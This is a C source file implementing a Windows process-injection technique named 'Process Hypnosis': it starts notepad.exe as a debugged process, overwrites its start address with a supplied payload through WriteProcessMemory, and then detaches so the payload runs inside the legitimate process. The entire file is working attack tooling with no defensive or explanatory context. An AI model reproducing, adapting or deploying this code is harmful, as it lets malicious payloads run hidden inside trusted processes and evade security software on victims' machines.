#include "ProcessHypnosis.h"

BOOL CreateTargetProcess
(
	_In_ LPCWSTR TargetProcessPath,
	_Out_ HANDLE* ProcessHandle,
	_Out_ DWORD* ProcessId
)
{

	STARTUPINFOW		si = { 0 };
	PROCESS_INFORMATION pi = { 0 };

	RtlSecureZeroMemory(&si, sizeof(STARTUPINFOW));
	RtlSecureZeroMemory(&pi, sizeof(PROCESS_INFORMATION));
	si.cb = sizeof(STARTUPINFOW);

	if (!CreateProcessW(TargetProcessPath, NULL, NULL, NULL, FALSE, DEBUG_ONLY_THIS_PROCESS, NULL, NULL, &si, &pi))
	{
		PRINT_ERROR("CreateProcessW");
		return FALSE;
	}

	*ProcessHandle	= pi.hProcess;
	*ProcessId		= pi.dwProcessId;

	return TRUE;

}

BOOLEAN 
ExecuteProcessHypnosis
(
	_In_ PVOID Payload,
	_In_ SIZE_T PayloadSize
)
{

	HANDLE		ProcessHandle	= NULL;

	DWORD		ProcessId		= 0;
	SIZE_T		BytesWritten	= 0;

	DEBUG_EVENT DebuggedEvent	= { 0 };

	RtlSecureZeroMemory(&DebuggedEvent, sizeof(DEBUG_EVENT));

	if (!CreateTargetProcess(L"C:\\Windows\\System32\\notepad.exe", &ProcessHandle, &ProcessId))
	{
		PRINT_ERROR("CreateTargetProcess");
		CloseHandle(ProcessHandle);
		return FALSE;
	}

	while (WaitForDebugEvent(&DebuggedEvent, INFINITE))
	{

		switch (DebuggedEvent.dwDebugEventCode)
		{


		case CREATE_THREAD_DEBUG_EVENT:
			break;
		case CREATE_PROCESS_DEBUG_EVENT:
			break;
		case EXCEPTION_DEBUG_EVENT:
			break;


		}

		if (!WriteProcessMemory(ProcessHandle, DebuggedEvent.u.CreateProcessInfo.lpStartAddress, Payload, PayloadSize, &BytesWritten))
		{
			PRINT_ERROR("WriteProcessMemory");
			return FALSE;
		}

		INFO("Wrote %zu bytes to target process", BytesWritten);

		if (!DebugActiveProcessStop(ProcessId))
		{
			PRINT_ERROR("DebugActiveProcessStop");
			return FALSE;
		}

		if (!ContinueDebugEvent(DebuggedEvent.dwProcessId, DebuggedEvent.dwThreadId, DBG_CONTINUE))
		{
			PRINT_ERROR("ContinueDebugEvent");
			return FALSE;
		}

	}

	if (ProcessHandle != NULL && ProcessHandle != INVALID_HANDLE_VALUE)
		CloseHandle(ProcessHandle);

	return TRUE;

}